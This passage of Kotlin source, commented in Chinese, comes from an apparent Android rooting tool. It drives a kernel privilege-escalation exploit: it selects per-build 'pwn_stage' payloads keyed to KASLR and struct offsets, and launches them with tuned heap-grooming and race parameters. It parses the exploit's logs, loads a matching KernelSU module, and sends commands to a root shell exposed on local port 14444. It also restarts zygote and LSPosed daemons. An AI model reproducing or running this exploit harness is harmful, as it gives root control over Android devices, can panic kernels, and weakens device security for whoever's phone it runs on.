            timeoutMs = 8_000
        )
        if ((before.stdout + before.stderr).contains("System server: connected", ignoreCase = true)) {
            return@runCatching "OK"
        }
        if (before.exitCode == 126 || before.exitCode == 127) {
            throw IllegalStateException("Root 通道执行失败（lspctl exit=${before.exitCode}），未执行软重启，请检查 HAN Root 授权")
        }

        // 2) 已移除 `ksud zygisk status/off` 死检查：官方/35257 的 ksud 不支持 zygisk 子命令，
        //    每次必返回 unrecognized subcommand；本流程使用独立 Zygisk Next（zygisksu），
        //    其守护进程由软重启的模块 post-fs-data.sh 拉起。

        // 3) 【2026-12-25 PGT-AN10 卡死根因】绝不再调用 `ksud soft-reboot`：
        //    Zygisk Next 1.5.3 自带 emulated-soft-reboot.sh 只有一行 `zygiskd exit`，
        //    ksud soft-reboot 会先让它主动退出（日志里的 `err:❌ User requested to exit!`），
        //    再执行 Android `stop`/`waitsys`/`start` 停启整个 framework，但 ksud 明确
        //    `services already started, skipping` 跳过模块 post-fs-data/service.sh，
        //    导致 zygiskd 停了再也没人拉起；同时 ksud 阻塞在 `waiting for boot complete`，
        //    屏幕黑屏/卡住数分钟（12:03:54→12:08:21 实证）。
        //    改为定向恢复：ZN 官方脚本重拉 zygiskd → 拉唯一 lspd → 必要时只重启 zygote。
        //    全程只用 execLocalSuOnly（本地 su），framework 重启窗口绝不回退 Shizuku。

        // 3.1) 只读确认 ZN 已注入；未注入时绝不在 live 系统跑 post-fs-data.sh（会硬重启），
        //      改由软重启重建注入链后再点修复。
        val znOk = ensureZygiskDaemon()
        logSink?.invoke("LSP_ZN_RESTORED=$znOk")
        if (!znOk) {
            throw IllegalStateException(
                "NEED_SOFT_REBOOT:当前 Zygisk Next 未注入 zygote，请在 KernelSU/SukiSU 管理器内执行软重启" +
                    "（保留临时 Root），完成后再点「修复 LSPosed」"
            )
        }

        // 3.2) LSPosed daemon 不在线时拉起唯一一个新 daemon
        var lspText = suLocal("$LSPCTL status 2>&1")
        if (!lspText.contains("LSPosed", ignoreCase = true) ||
            lspText.contains("cannot connect", ignoreCase = true)
        ) {
            suLocal("setsid $DAEMON --force </dev/null >/data/local/tmp/han_lspd.log 2>&1 &")
            for (i in 0 until 12) {
                Thread.sleep(1000)
                lspText = suLocal("$LSPCTL status 2>&1")
                if (lspText.contains("LSPosed", ignoreCase = true) &&
                    !lspText.contains("cannot connect", ignoreCase = true)) break
            }
        }
        logSink?.invoke("LSP_DAEMON_STATE: ${lspText.take(160)}")

        // 3.3) system_server 还未连上 bridge 时，只重启 zygote（不执行 stop/start，不丢临时 Root）
        for (round in 0..1) {
            if (lspText.contains("System server: connected", ignoreCase = true)) {
                return@runCatching "OK"
            }
            if (round == 1) break
            logSink?.invoke("LSP_RESTART_ZYGOTE_ONLY")
            suLocal("setprop ctl.restart zygote", 6_000)
            for (i in 0 until 15) {
                Thread.sleep(2000)
                lspText = suLocal("$LSPCTL status 2>&1")
                if (lspText.contains("System server: connected", ignoreCase = true)) {
                    return@runCatching "OK"
                }
            }
        }
        val znText = suLocal("/data/adb/ksu/bin/znctl status 2>&1")
        throw IllegalStateException(
            "修复未完成（ZN: ${znText.take(80)}；LSP: ${lspText.take(80)}），请完整重启后重试"
        )
    }

    /** 只走本地 su 执行并合并 stdout/stderr，任何异常都返回空串，避免框架重启窗口卡死或提前中断修复链。 */
    private fun suLocal(cmd: String, timeoutMs: Int = 8_000): String {
        val r = runCatching { execLocalSuOnly(cmd, timeoutMs) }.getOrNull() ?: return ""
        return (r.stdout + "\n" + r.stderr).trim()
    }

    /**
     * 只读检查 Zygisk Next 是否已注入 zygote；绝不在已启动的系统上执行 ZN 的
     * post-fs-data.sh / service.sh 去强制重拉 zygiskd。
     *
     * 【2026-12-26 硬重启根因】PGT-AN10 11:35:11 与 REA-AN00 22:21:16 两份日志
     * 都停在 `LSP_ZN_RESTART:` 之后立刻硬重启：late-load KernelSU 后 zygote 已运行，
     * 此时跑 ZN post-fs-data.sh 会拉起 zygiskd 对正在运行的 zygote 做 live ptrace
     * 注入，触发内核 panic（AP_S_PANIC）。ZN 注入只能由软重启/开机流程重建，
     * 不能在 live 系统里强推。这里改成只读判定，由调用方引导用户软重启。
     */
    private fun ensureZygiskDaemon(): Boolean {
        val znctl = "/data/adb/ksu/bin/znctl"
        val znText = suLocal("$znctl status 2>&1")
        if (isZygiskInjected(znText)) return true
        logSink?.invoke("LSP_ZN_NOT_INJECTED: ${znText.take(160)}")
        return false
    }

    /**
     * 软重启后补拉 LSPosed daemon（临时 Root 下 daemon 不会随 soft-reboot 自启）。
     * 仅在 ZygiskNext 已注入（inject_state:1）且 lspctl 连不上 daemon 时执行，
     * 全程静默、只写日志，不重启 zygote/system_server，零卡屏风险。
     * 由 MainActivity.checkRootState() 在 lsp_fix_pending 标记下调用一次。
     */
    fun ensureLspDaemon(): Result<String> = runCatching {
        val LSPCTL = "/data/adb/ksu/bin/lspctl"
        val ZNCTL = "/data/adb/ksu/bin/znctl"
        if (!isZygiskInjected(suLocal("$ZNCTL status 2>&1")) && !ensureZygiskDaemon()) {
            return@runCatching "SKIP_NO_ZYGISK"
        }
        val s = suLocal("$LSPCTL status 2>&1")
        if (s.contains("LSPosed", ignoreCase = true) &&
            !s.contains("cannot connect", ignoreCase = true)) {
            if (s.contains("System server: connected", ignoreCase = true)) {
                return@runCatching "STARTED_CONNECTED"
            }
            logSink?.invoke("LSP_DAEMON_ONLINE_BUT_SYS_NOT_CONNECTED")
            return@runCatching "STARTED_SYS_NOT_CONNECTED"
        }
        // ksud services 在软重启后会因 `services already started, skipping` 跳过模块脚本，
        // 这里直接拉唯一 daemon（脱离 App 生命周期），本地 su 通道执行。
        suLocal("setsid /data/adb/modules/zygisk_lsposed/daemon --force " +
            "</dev/null >/data/local/tmp/han_lspd.log 2>&1 &")
        var daemonOnline = false
        for (i in 0 until 20) {
            Thread.sleep(500)
            val c = suLocal("$LSPCTL status 2>&1")
            if (c.contains("LSPosed", ignoreCase = true) &&
                !c.contains("cannot connect", ignoreCase = true)) {
                daemonOnline = true
                logSink?.invoke("LSP_DAEMON_RESTARTED_AFTER_SOFT_REBOOT")
                break
            }
        }
        if (!daemonOnline) return@runCatching "DAEMON_START_FAILED"
        // 如实记录 system_server 是否已连接；daemon 晚于 system_server fork 时仍可能 not connected。
        val sysText = suLocal("$LSPCTL status 2>&1")
        if (sysText.contains("System server: connected", ignoreCase = true)) {
            "STARTED_CONNECTED"
        } else {
            logSink?.invoke("LSP_DAEMON_ONLINE_BUT_SYS_NOT_CONNECTED")
            "STARTED_SYS_NOT_CONNECTED"
        }
    }

    private fun execDenied(r: ExecResult): Boolean {
        val text = r.stdout + r.stderr
        return r.exitCode == 126 || r.exitCode == 127 ||
            text.contains("inaccessible", ignoreCase = true) ||
            text.contains("not found", ignoreCase = true) ||
            text.contains("denied", ignoreCase = true) ||
            text.contains("not permitted", ignoreCase = true) ||
            text.contains("rejected", ignoreCase = true) ||
            text.contains("not allowed", ignoreCase = true) ||
            text.contains("read-only", ignoreCase = true)
    }

    /** 以 root 执行命令：14444 root socket → 本地 su → Shizuku su（不把 Shell 授权当唯一通道） */
    private fun execRoot(cmd: String, timeoutMs: Int = 30_000): ExecResult {
        val quoted = cmd.replace("'", "'\\''")
        val attempts = listOf(
            { execRootSocket(cmd, timeoutMs) },
            { execLocalRoot(cmd, timeoutMs) },
            { exec("su -c '$quoted'", timeoutMs) }
        )
        var last: ExecResult? = null
        for (run in attempts) {
            val r = runCatching { run() }.getOrNull() ?: continue
            last = r
            if (!execDenied(r)) return r
        }
        return last ?: throw IllegalStateException("无可用 Root 通道")
    }

    /** 直接连接 root_payload 暴露的 127.0.0.1:14444 root shell */
    private fun execRootSocket(cmd: String, timeoutMs: Int): ExecResult {
        val socket = java.net.Socket()
        try {
            socket.connect(java.net.InetSocketAddress("127.0.0.1", 14444), 3_000)
            socket.soTimeout = timeoutMs
            val writer = socket.getOutputStream().bufferedWriter()
            writer.write(cmd)
            writer.write("\n")
            writer.flush()
            socket.shutdownOutput()
            val out = socket.getInputStream().bufferedReader().use { it.readText() }
            val result = ExecResult(0, out, "")
            logExec(cmd, result, "socket:14444")
            return result
        } finally {
            runCatching { socket.close() }
        }
    }

    /** App 直接调用 su（KernelSU 已授权时可用）。
     *  【坑】App 进程 PATH 里通常没有 su，直接 ProcessBuilder("su") 会报
     *  "Cannot run program su: error=2"。这里按绝对路径逐个兜底。 */
    private fun execLocalRoot(cmd: String, timeoutMs: Int): ExecResult {
        val candidates = listOf(
            "/data/adb/ksu/bin/su",
            "/system/bin/su",
            "/system/xbin/su",
            "/sbin/su",
            "/su/bin/su",
            "su"
        )
        var lastError: Throwable? = null
        var lastResult: ExecResult? = null
        for (su in candidates) {
            val p = try {
                ProcessBuilder(su, "-c", cmd).redirectErrorStream(true).start()
            } catch (e: Throwable) {
                lastError = e
                continue
            }
            val out = StringBuilder()
            val reader = Thread {
                BufferedReader(InputStreamReader(p.inputStream)).forEachLine { out.appendLine(it) }
            }
            reader.isDaemon = true
            reader.start()
            val finished = p.waitFor(timeoutMs.toLong(), java.util.concurrent.TimeUnit.MILLISECONDS)
            if (!finished) {
                try { p.destroy() } catch (_: Throwable) {}
                throw IllegalStateException("root 命令超时")
            }
            reader.join(1000)
            val result = ExecResult(p.exitValue(), out.toString(), "")
            logExec(cmd, result, "su:local:$su")
            // 【坑】/data/adb/ksu/bin/su 对 App 常不可读，会先返回 Permission denied；
            // 旧逻辑在这里直接 return，根本不会试 /system/bin/su，导致已授权仍判无 Root。
            if (!execDenied(result)) return result
            lastResult = result
        }
        return lastResult ?: throw IllegalStateException("未找到 su：${lastError?.message ?: "路径均不可用"}")
    }

    /**
     * 读取设备信息，用于兼容性校验（机型/内核/开机时长/KSU 状态）。
     * 这些属性在 App 沙箱内即可直接读取，不依赖 Shizuku 授权——
     * getprop=Build.MODEL、uname=System.getProperty("os.version")、/proc/uptime、/proc/modules 均普通可读。
     */
    fun deviceInfo(): DeviceInfo {
        val model = try { android.os.Build.MODEL } catch (e: Throwable) { "" }
        val uname = try { System.getProperty("os.version")?.trim() ?: "" } catch (e: Throwable) { "" }
        // ro.build.display.id 在普通 App 沙箱内可读，荣耀 MagicOS 上就是完整系统版本串
        val systemRaw = try {
            android.os.Build.DISPLAY?.trim()?.ifEmpty { android.os.Build.VERSION.RELEASE } ?: android.os.Build.VERSION.RELEASE
        } catch (e: Throwable) { android.os.Build.VERSION.RELEASE }
        // MagicOS 展示：去掉前缀里的机型串（MAG-AN00），只留版本号
        val system = if (model.isNotEmpty() && systemRaw.startsWith(model, ignoreCase = true))
            systemRaw.substring(model.length).trim().ifEmpty { systemRaw }
        else systemRaw
        // /proc/uptime 在部分 App 沙箱下不可读，改用系统 API（含深度睡眠，等价于开机至今）
        val uptime = try { android.os.SystemClock.elapsedRealtime() / 1000L } catch (e: Throwable) { 0L }
        val ksuLoaded = try {
            java.io.File("/proc/modules").readText().contains("kernelsu", ignoreCase = true)
        } catch (e: Throwable) { false }
        return DeviceInfo(model, system, uname, uptime, ksuLoaded)
    }

    enum class KernelMode { TARGET_515194, TARGET_515180, KSU_510, UNSUPPORTED }

    data class DeviceInfo(val model: String, val systemVersion: String, val kernel: String,
                          val uptimeSec: Long, val ksuLoaded: Boolean) {
        /**
         * 5.15.194/5.15.180 走各自内置 payload + ko_patch；5.10.* 走 143204 竞态链（pwn_stage_510 + ko_patch）；其他内核拦截。
         * 【放宽哈希】同一安卓大版本的内核通常是同一份 GKI 构建，但实测 5.15.194 的不同构建
         * （MAG-AN00 gd1cdcc28f0f7 vs AMM-AN00 gef70c8ac1ab0）符号地址整体偏移且
         * sk_buff/io_ring_ctx/task_struct 布局不同，必须按完整构建串分流 payload。
         */
        val kernelMode: KernelMode
            get() = when {
                kernel.startsWith("5.15.194-") -> KernelMode.TARGET_515194
                kernel.startsWith("5.15.180-") -> KernelMode.TARGET_515180
                kernel.startsWith("5.10.") -> KernelMode.KSU_510
                else -> KernelMode.UNSUPPORTED
            }
        /** 兼容行展示用：完整内核版本串（含构建哈希），便于反馈时定位具体构建 */
        val kernelDisplay: String
            get() = kernel.ifEmpty { "-" }
        /** 兼容行只显示数字部分，如 5.15.194 / 5.10.236 / 6.1.157 */
        val kernelShort: String
            get() = Regex("^\\d+\\.\\d+\\.\\d+").find(kernel)?.value ?: kernel.ifEmpty { "-" }
        val supportedKernel: Boolean
            get() = kernelMode != KernelMode.UNSUPPORTED
        val pwnAsset: String
            get() = when (kernelMode) {
                KernelMode.TARGET_515180 -> "pwn_stage_180"
                KernelMode.TARGET_515194 ->
                    // 同为 5.15.194 但不同 GKI 构建的符号地址与 BTF 结构布局不同，必须按完整构建串分流，
                    // 否则 stage A 用错 slide 基准会算出非 2MB 对齐的 slide → QUARANTINE（防 panic）。
                    // gd1cdcc28f0f7 = 90GT/荣耀200/MAA；gef70c8ac1ab0 = 荣耀300；
                    // gfdd1bccc32be = 荣耀 Power DVD-AN80（io_ring_ctx 1728，work 偏移 1272/1472）。
                    if (kernel.contains("gfdd1bccc32be")) "pwn_stage_gfdd"
                    else if (kernel.contains("gef70c8ac1ab0")) "pwn_stage_amm"
                    else "pwn_stage"
                KernelMode.KSU_510 ->
                    // 5.10 GKI 构建的 143204 参数不同（fair_sched_class / security_hook_heads / 5 个 cfi_jt），
                    // 按完整构建串分流，避免用错 slide 基准导致提权失败（stage A slide_ok=0）。
                    // g240cf8782771 = AGI-AN00/X60 GT 5.10.252，符号地址整体偏移，单独标定。
                    if (kernel.contains("g240cf8782771")) "pwn_stage_240cf"
                    else if (kernel.contains("g3f22bda13048")) "pwn_stage_510_g3f22bd"
                    // 【2026-12-25 ALT-AN00 实验】5.10.252 parrot g839eb53a56c3：12-23/12-25 共 24 组
                    // 全绿门限全部 pooo=1 rmem=1344 bl=0 root=0，零次 rmem=0；同平台 ALI-AN00(g4b262e)
                    // 也 6/6 全 1344。单独编 pwn_stage_510_alt 开 KP_RMEM_ALLOW_EXTRA=1344U 做可证伪实验：
                    // 若 Stage A 能过说明 1344 只是无害残留；若 QUARANTINE stage A leak invalid 则此路不通。
                    // 只对 g839eb53 生效，不影响 LGE/ALI 等其它 5.10 构建。
                    else if (kernel.contains("g839eb53a56c3")) "pwn_stage_510_alt"
                    else "pwn_stage_510"
                else -> "pwn_stage"
            }
        /**
         * vermagic 必须跟设备实际内核 release 完全一致，否则 insmod 报 "vermagic mismatch"。
         * 放宽哈希后不能再用内置常量，改用设备内核串 + 固定的 SMP/modversions 后缀。
         */
        val koVermagic: String
            get() = "$kernel SMP preempt mod_unload modversions aarch64"
        /** 按内核构建串与 GKI 分支选择 ABI 匹配的 ko：5.10 用官方 5.10 预编译 ko，AMM 用单独编译 ko，其余沿用 Magic5 ko。 */
        val koAsset: String
            get() = when {
                // 【2026-12-24 LGE-AN00 根因】5.10 不能硬套为 5.15 编译的 ksu-magic5 ko：
                // 符号名不同（_printk vs printk、__alloc_pages vs __alloc_pages_nodemask、
                // __cfi_slowpath_diag vs __cfi_slowpath、__clean_dcache_area_pou/poc），且
                // 5.10 没有 set_cred_ucounts / cred->ucounts 字段，硬加载要么 Unknown symbol
                // 拒载，要么按错 cred 偏移写坏凭据。改用 KernelSU 官方 v3.3.2 release 的
                // 5.10 预编译 ko（原生 5.10 结构布局与符号，原生 UAPI=7，与官方 v3.3.2 管理器配套）。
                kernelMode == KernelMode.KSU_510 ->
                    // 【2026-12-25 REA-AN00 根因】官方 GKI 5.10.252 ko 按 GKI task_struct 布局
                    // 编译（pid=0x5c8/cred=0x780/fs=0x7b8），而 REA 厂商 5.10.236 内核实际为
                    // pid=0x5f8/cred=0x7b8/fs=0x7f0，setup_mount_ns 把 cred 当 fs 操作导致
                    // [6/7] insmod 直接 panic 重启。改用 ACK 5.10.236 + REA 真实 config 编译的
                    // 专用 ko（_Static_assert 与反汇编双重校验布局，UAPI6 匹配 SukiSU Nova 35000）。
                    if (kernel.contains("g3f22bda13048")) "ksu-rea-g3f22bda.ko"
                    else if (kernel.contains("android13")) "ksu-332-android13-510.ko"
                    else "ksu-332-android12-510.ko"
                kernel.contains("gef70c8ac1ab0") -> "ksu-amm-gef70c8a.ko"
                else -> "ksu-magic5-35257-uapi6.ko"
            }
    }

    /**
     * 把 assets/bin 里的二进制和 ko 释放到 App 外部专属目录，
     * 再由 Shizuku shell 拷贝到 /data/local/tmp 并 chmod 755。
     * 该目录 App 可写、shell 可读，无需 MANAGE_EXTERNAL_STORAGE。
     */
    fun releaseAssets(context: Context): Result<Unit> = runCatching {
        // app 专属外部目录：app 可写，Shizuku(shell) 可读，无需 MANAGE_EXTERNAL_STORAGE
        val extDir = context.getExternalFilesDir(null)
            ?: throw IllegalStateException("外部存储不可用")
        // 先清掉上一轮残留进程，避免 cp 到正在执行的二进制时报 Text file busy
        // 同时删除陈旧的 KASLR/标记文件：重启后 KASLR 重新随机化，旧 slide 会导致
        // pwn_stage stage2 写错内核地址触发 panic，必须每次从干净状态开始
        exec("pkill -x pwn_stage 2>/dev/null; pkill -x root_payload 2>/dev/null; rm -f $DEV/SLIDE_FLAG $DEV/ROOTED_FLAG $DEV/pwn_auto.log; sleep 0.2")
        val list = context.assets.list("bin") ?: emptyArray()
        for (name in list) {
            val publicFile = java.io.File(extDir, name)
            context.assets.open("bin/$name").use { input ->
                publicFile.outputStream().use { out -> input.copyTo(out) }
            }
            // 路径去空格处理：sh -c 里用引号包裹
            val src = publicFile.absolutePath
            val res = exec("rm -f $DEV/$name; cp '$src' $DEV/$name && chmod 755 $DEV/$name", timeoutMs = 30_000)
            if (res.exitCode != 0) throw IllegalStateException("release $name failed: ${res.stderr}")
        }
        // 两套 payload 都随包发布，按当前内核把其中一份落为 /data/local/tmp/pwn_stage，
        // 保持进程名不变，便于 pkill/pgrep 与既有日志链路继续工作。
        val selected = deviceInfo().pwnAsset
        val selectedSrc = java.io.File(extDir, selected).absolutePath
        val selectRes = exec("cp '$selectedSrc' $PWN && chmod 755 $PWN", timeoutMs = 30_000)
        if (selectRes.exitCode != 0) throw IllegalStateException("select $selected failed: ${selectRes.stderr}")
    }

    /**
     * 严格还原 uarbuild/auto_run.sh 的"开机满 3 分钟 + 连续 3 次稳定"机制：
     *   sys.boot_completed == 1 && uptime >= 180 && idle >= 550
     * 三个条件同时满足才记 1 次稳定；任意一次不满足立刻清零重来；
     * 连续 stableRounds(3) 次满足才返回；每轮固定 sleep 8s；最多 maxRounds(90) 轮。
     * idle 取自真实命令 `top -b -n 1 -m 1 2>/dev/null | sed -n '4p'` 中的 `NNN%idle`，
     * 而不是 /proc/loadavg 近似值（原脚本实测 18:26 出现 idle 9->579 波动，单次高会误判）。
     */
    fun waitForIdle(
        minUptimeSec: Long = 180,
        minIdle: Int = 550,
        stableRounds: Int = 3,
        maxRounds: Int = 90,
        onProgress: (String) -> Unit
    ) {
        // 兼容 "93%idle" / "93% idle" / "93.0%idle" 等 toybox top 输出格式
        val idleRe = Regex("""(\d+(?:\.\d+)?)%?\s*idle""", RegexOption.IGNORE_CASE)
        var stable = 0
        var firstEligibleRound = 0
        for (round in 1..maxRounds) {
            val boot = execSafe("getprop sys.boot_completed").trim()
            val uptime = execSafe("cat /proc/uptime").trim().split(" ")
                .firstOrNull()?.toDoubleOrNull()?.toLong() ?: 0L
            val topLine = execSafe("top -b -n 1 -m 1 2>/dev/null | sed -n '4p'")
            val idle = idleRe.find(topLine)?.groupValues?.get(1)?.toDoubleOrNull()?.toInt() ?: 0

            if (boot == "1" && uptime >= minUptimeSec && firstEligibleRound == 0) {
                firstEligibleRound = round
            }
            // 开机已满足但 idle 长时间不达标：直接终止，避免一直空等
            if (firstEligibleRound > 0 && round - firstEligibleRound >= 20 && stable < stableRounds) {
                throw IllegalStateException(
                    "CPU 负载持续偏高（idle<$minIdle%），请关闭高占用应用后稍后再试"
                )
            }

            val ok = boot == "1" && uptime >= minUptimeSec && idle >= minIdle
            stable = if (ok) stable + 1 else 0

            onProgress("等待稳定 [$round/$maxRounds] boot=$boot uptime=${uptime}s " +
                       "idle=${idle}% 门槛=$minIdle% stable=$stable/$stableRounds")

            if (stable >= stableRounds) return
            Thread.sleep(8000)
        }
        throw IllegalStateException(
            "等待稳定超时：${maxRounds} 轮内未达成 " +
            "boot=1 && uptime>=${minUptimeSec}s && idle>=${minIdle}% 连续 ${stableRounds} 次"
        )
    }

    /** 执行提权：后台 setsid 启动 pwn_stage，轮询结果。
     *  统一走全量扫描；payload 内部已把实机验证成功的 CPU/delay 组合前置，
     *  既保留完整组合覆盖，又优先复现已知命中点。 */
    fun runExploit(onProgress: (String) -> Unit): Result<Unit> = runCatching {
        fun killPwn() {
            exec("pkill -x pwn_stage 2>/dev/null; pkill -x root_payload 2>/dev/null")
        }
        // 【2026-12-24 20:23 旧方案教训，2026-12-25 纠正】
        // 旧 lgeTargeted 只看 19:15 一次成功 + 20:03 两次命中就锁死 {2,3,6,4} 非扫描模式
        // （并把 delay 缩到 40~80us、删掉 84~208us）。但 20:03 那两次其实全是 'B' 哨兵
        // STAGEA_INVALID 假命中；且 12-25 05:50 全量扫描日志实证：{2,3,6,4} 扫满 3 pass 未中，
        // 真正命中 Stage A 和 PWN_SUCCESS 的是第 3 组 {0,5,6,4}（old=0 morph=5 v=6 q=4）。
        // 现改回 REBIRTH_SCAN=1 全量 32 组扫描（成功组合仍前置：{2,3,6,4} 第 0 组、{0,5,6,4} 第 3 组，
        // 05:50 实测 11s 即切到第 3 组）+ 完整 40 档 delay（40~208us）+ prefill=2560/groom=40ms。
        // 保留的优化仅有：'B' 哨兵 QUARANTINE 重试时在【全量扫描模式下】轮换 prefill/groom 相位，
        // 不再锁 CPU 组合、不裁剪 delay 表。
        val lgeKernel = deviceInfo().kernel.contains("g49e82b2e0691")
        val alt839Kernel = deviceInfo().kernel.contains("g839eb53a56c3")
        val agi240Kernel = deviceInfo().kernel.contains("g240cf8782771")
        // 60 Plus (ALT-AN00 parrot)：tol=1344 已过门限，但 Stage A 偶发读回 aux 自身 'B'。
        // QUARANTINE 重试时轮换 prefill/groom 相位，规避固定 slab 相位不匹配。
        fun altScanEnv(phase: Int): String {
            val prefills = intArrayOf(2048, 2560, 2816, 2304, 2944, 2176, 2688)
            val grooms = intArrayOf(20, 40, 30, 60, 45, 25, 50)
            val p = prefills[phase % prefills.size]
            val g = grooms[phase % grooms.size]
            return "env REBIRTH_SCAN=1 REBIRTH_TIMING=1 " +
                "REBIRTH_PREFILL_PLAIN=$p REBIRTH_GROOM_WAIT_MS=$g "
        }
        // X60 GT (g240cf8782771)：behind=2048B 让 skb data 落 kmalloc-4k，
        // 而 io_ring_ctx(1728B) 在 kmalloc-2k，导致 Stage A 命中 rmem=0 后
        // MSG_PEEK 只读到自己的 'B' 哨兵。QUARANTINE 重试时轮换 behind 尺寸，
        // 优先 kmalloc-2k 同 cache 档位（512/1024B -> data ~1216/1728B）。
        fun agi240ScanEnv(phase: Int): String {
            val bsz = intArrayOf(512, 1024, 256, 1536, 64, 2048)[phase % 6]
            val p = intArrayOf(2560, 2304, 2816, 2176, 2944)[phase % 5]
            val g = intArrayOf(40, 25, 60, 30, 45)[phase % 5]
            return "env REBIRTH_SCAN=1 REBIRTH_TIMING=1 " +
                "KP_BEHIND_SIZE=$bsz REBIRTH_PREFILL_PLAIN=$p REBIRTH_GROOM_WAIT_MS=$g "
        }
        fun lgeScanEnv(phase: Int): String {
            val prefills = intArrayOf(2560, 2304, 2816, 2176, 2944, 2432, 2688)
            val grooms = intArrayOf(40, 25, 60, 45, 30)
            val p = prefills[phase % prefills.size]
            val g = grooms[phase % grooms.size]
            return "env REBIRTH_SCAN=1 REBIRTH_TIMING=1 " +
                "REBIRTH_PREFILL_PLAIN=$p REBIRTH_GROOM_WAIT_MS=$g "
        }
        fun startStage(env: String) {
            // 【坑】环境变量必须经 env 传给 setsid 启动的程序。直接写 `setsid REBIRTH_SCAN=1 ./pwn_stage`
            // 会让 setsid 把 "REBIRTH_SCAN=1" 当作可执行文件名，报 No such file 后什么都没跑。
            // 这里的 env 可能由全量扫描分支传入（已含 env），也可能由 QUARANTINE 定向重试分支传入
            // （只有 KEY=VALUE），统一补齐 env 前缀，避免重试分支再次踩坑。
            val finalEnv = if (env.trimStart().startsWith("env ")) env else "env $env"
            // LGE 下清掉可能残留的 /data/local/tmp/pwn_opts（load_opts_file 用 setenv(...,1) 会覆盖 env）
            val cleanOpts = if (lgeKernel) "rm -f $DEV/pwn_opts; " else ""
            exec("cd $DEV && $cleanOpts rm -f pwn_auto.log && (setsid ${finalEnv}./pwn_stage > pwn_auto.log 2>&1 < /dev/null &)", timeoutMs = 15_000)
            Thread.sleep(1500)
            val alive = execSafe("pgrep -x pwn_stage | head -1").trim()
            if (alive.isEmpty()) {
                val bootLog = execSafe("cat $DEV/pwn_auto.log 2>/dev/null").trim()
                killPwn()
                throw IllegalStateException(
                    "pwn_stage 启动失败" + if (bootLog.isNotEmpty()) "\n$bootLog" else ""
                )
            }
        }
        fun dumpDiagnostics(terminal: String) {
            if (!terminal.contains("STEP_ALL_FAILED") &&
                !terminal.contains("QUARANTINE") &&
                !terminal.contains("STAGEA_INVALID")) return
            val combos = execSafe("grep -a 'STEP SCAN combo=' $DEV/pwn_auto.log | tail -n 6").trim()
            val gates = execSafe("grep -aE 'RACEGATE|RACEPOST|RACETIME|RACELANE' $DEV/pwn_auto.log | tail -n 12").trim()
            // 全绿前置门限（usable_gate=1）与紧邻的 RACEPOST 配对：RACEGATE 后跟
            // RACETIME/RACELANE/（偶发 quarantine）/RACEPOST，用 -A5 取全再过滤，
            // 直接看到 pooo/rmem/bl/rme/root 的真实值，定位 post-gate 清零卡在哪一项。
            val gatePost = execSafe(
                "grep -a -A5 'RACEGATE .*ooo=1 vd=1 ps=1 pi=1 conn=1 lbv=1' $DEV/pwn_auto.log | " +
                "grep -aE 'RACEGATE|RACEPOST' | head -12"
            ).trim()
            val stageA = execSafe(
                "grep -aE 'STAGEA|STEPSCAN|STEPCRED|STEPRING|STEPTIMING|STAGEA_INVALID' $DEV/pwn_auto.log | tail -n 24"
            ).trim()
            // 全量汇总不被 tail 截断：96 轮里只要任一 bsize 档出现 PIPEHIT/非 'B' 读回/排空命中都能看到
            val altSummary = execSafe(
                "echo pipehit=\$(grep -ac 'STAGEA_PIPEHIT' $DEV/pwn_auto.log); " +
                "echo drainhit=\$(grep -ac 'STAGEA_DRAINHIT' $DEV/pwn_auto.log); " +
                "echo drainempty=\$(grep -ac 'STAGEA_DRAINEMPTY' $DEV/pwn_auto.log); " +
                "echo miss=\$(grep -ac 'STAGEA_MISS' $DEV/pwn_auto.log); " +
                "echo non_sentinel=\$(grep -a 'STAGEA_BATCH' $DEV/pwn_auto.log | grep -acv 'raw=0x0 work1=0x0'); " +
                "grep -aE 'STAGEA_PIPEHIT|STAGEA_DRAINHIT|STAGEA_DRAINEMPTY' $DEV/pwn_auto.log | head -6; " +
                "grep -a 'STAGEA_BATCH' $DEV/pwn_auto.log | grep -av 'raw=0x0 work1=0x0' | head -6; " +
                "grep -a 'STAGEA_MISS' $DEV/pwn_auto.log | awk '{print \$3, \$6}' | sort | uniq -c | head -12"
            ).trim()
            val stages = execSafe(
                "grep -aE 'STEPBINFO|STEPBAUX|STEPB2_GONE|STEPFCLONE|STEPSPRAY|STEPCAPS|STEPBTRIGGER|STEP attempt' $DEV/pwn_auto.log | tail -n 6"
            ).trim()
            // 关键门限统计：pi=1 / conn=1 各出现多少次，并抓一条 pi=1 的参数行。
            val piStat = execSafe(
                "echo total=\$(grep -ac 'RACEGATE ' $DEV/pwn_auto.log); " +
                "echo pi1=\$(grep -a 'RACEGATE ' $DEV/pwn_auto.log | grep -ac 'pi=1'); " +
                "echo conn1=\$(grep -a 'RACEGATE ' $DEV/pwn_auto.log | grep -ac 'conn=1'); " +
                "echo ooo1=\$(grep -a 'RACEGATE ' $DEV/pwn_auto.log | grep -ac 'ooo=1'); " +
                "grep -a 'RACEGATE ' $DEV/pwn_auto.log | grep -a 'pi=1' | head -1"
            ).trim()
            if (combos.isNotEmpty()) onProgress("扫描组合尾部:\n$combos")
            if (altSummary.isNotEmpty()) onProgress("Stage A 汇总:\n$altSummary")
            if (stageA.isNotEmpty()) onProgress("Stage A 采样:\n$stageA")
            if (gates.isNotEmpty()) onProgress("门限采样:\n$gates")
            if (gatePost.isNotEmpty()) onProgress("全绿门限配对:\n$gatePost")
            if (piStat.isNotEmpty()) onProgress("门限统计:\n$piStat")
            if (stages.isNotEmpty()) onProgress("阶段采样:\n$stages")
        }
        // 返回 true=成功；false=本阶段未命中；异常=启动失败/卡死/全量失败。
        fun runStage(
            env: String, label: String, timeoutMs: Long, stallLimitMs: Long, fatalOnMiss: Boolean,
            stageBBudgetMs: Long = 180_000L
        ): Boolean {
            onProgress(label)
            killPwn()
            startStage(env)
            var deadline = System.currentTimeMillis() + timeoutMs
            // 【坑 2026-12-20】旧版用"日志文件字节数是否增长"判断是否有进展。但 payload
            // 卡死时会在同一 attempt 上反复刷 STEP 行，文件大小持续增长，size 判据永远
            // 认为"还活着"→ 无限空转到系统 watchdog / 温度保护重启（X50 实测卡在 attempt
            // 53/88 反复刷 6 分半后整机重启）。改为看"最新进度行内容是否变化"：attempt 号
            // 或时序参数不变即判定卡死，配合全量扫描的硬时长上限，双保险。
            var lastProgress = ""
            var lastChange = System.currentTimeMillis()
            val stageStart = System.currentTimeMillis()
            // 【2026-12-22 ELI-AN00】是否曾读到过进度行。不能直接用 lastProgress.isNotEmpty()
            // 判断"是否已开始"：grep 偶发读不到日志时 latest 为空，若此时把 lastProgress 置空，
            // 停滞守卫 lastProgress.isNotEmpty() 会变 false，看门狗被静默禁用 → 无限"提权进行中"
